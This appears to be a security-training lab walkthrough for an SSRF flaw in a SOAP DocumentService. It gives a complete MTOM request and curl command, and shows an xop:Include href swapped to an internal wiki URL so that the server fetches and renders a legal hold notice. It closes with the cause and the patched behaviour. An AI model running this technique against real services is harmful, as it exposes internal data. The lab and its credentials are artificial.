# SOAP-05 · An include that is not an attachment

## Goal

Get the legal hold notice from the internal wiki (`wiki.nexalink.internal/legal/hold`) into a document rendered by
the SOAP DocumentService.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`). Under
   **Settings → API keys**, create a key: SOAP calls authenticate with a WS-Security UsernameToken whose password
   is the API key.
2. Read the description at http://127.0.0.1:9080/soap/DocumentService?wsdl. `RenderDocument` takes a `Title` and
   `Content`: base64 HTML, or, for large documents, an MTOM attachment referenced with an `xop:Include` element.
3. Send a normal MTOM message: a `multipart/related` request whose root part is the envelope and whose second part
   is the HTML, with the include pointing at the part's Content-ID. Save as `mtom.txt` (CRLF line ends), with your
   key in place of `KEY`:

   ```
   --b1
   Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
   Content-ID: <root@nexalink>

   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Header>
   <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
   <wsse:UsernameToken><wsse:Username>maya.chen</wsse:Username><wsse:Password>KEY</wsse:Password>
   </wsse:UsernameToken></wsse:Security></s:Header><s:Body>
   <d:RenderDocument xmlns:d="urn:nexalink:document"><d:Title>Dock 4 inspection</d:Title><d:Content>
   <xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="cid:inspection@nexalink"/>
   </d:Content></d:RenderDocument></s:Body></s:Envelope>
   --b1
   Content-Type: text/html
   Content-ID: <inspection@nexalink>

   <html><body><h2>Dock 4 inspection</h2><p>Pallets checked: 48.</p></body></html>
   --b1--
   ```

   ```
   curl -s http://127.0.0.1:9080/soap/DocumentService -H 'SOAPAction: "urn:nexalink:document#RenderDocument"' \
     -H 'Content-Type: multipart/related; type="application/xop+xml"; start="<root@nexalink>"; start-info="text/xml"; boundary="b1"' \
     --data-binary @mtom.txt
   ```

   The answer holds `Pages`, `Bytes` and the PDF in `Document` (base64).
4. Change the include's href from `cid:inspection@nexalink` to an address:

   ```xml
   <xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="http://wiki.nexalink.internal/legal/hold"/>
   ```

   (the HTML part can stay or go). Send it again. Decode `Document` and open the PDF: it shows the wiki's
   **Legal hold notice** with its **matter reference**. The academy marks the lab solved.

## Why it works

XOP defines `xop:Include/@href` as a reference to a MIME part of the same message, a `cid:` URI. The
`soap.document.render` operation handles `cid:` references, and passes any other href to `requests.get()` as a URL.
The export service makes that request from inside the network, and the answer is rendered into the PDF you receive.

## In the patched build

An `xop:Include` may only name a MIME part of the message: anything but a `cid:` reference is refused before any
request, and the answer is a SOAP fault (`Client.InvalidReference`, "An xop:Include must reference a MIME part of
this message (cid:)."). The academy records the attempt as *blocked*. MTOM messages with `cid:` parts render
exactly as before.
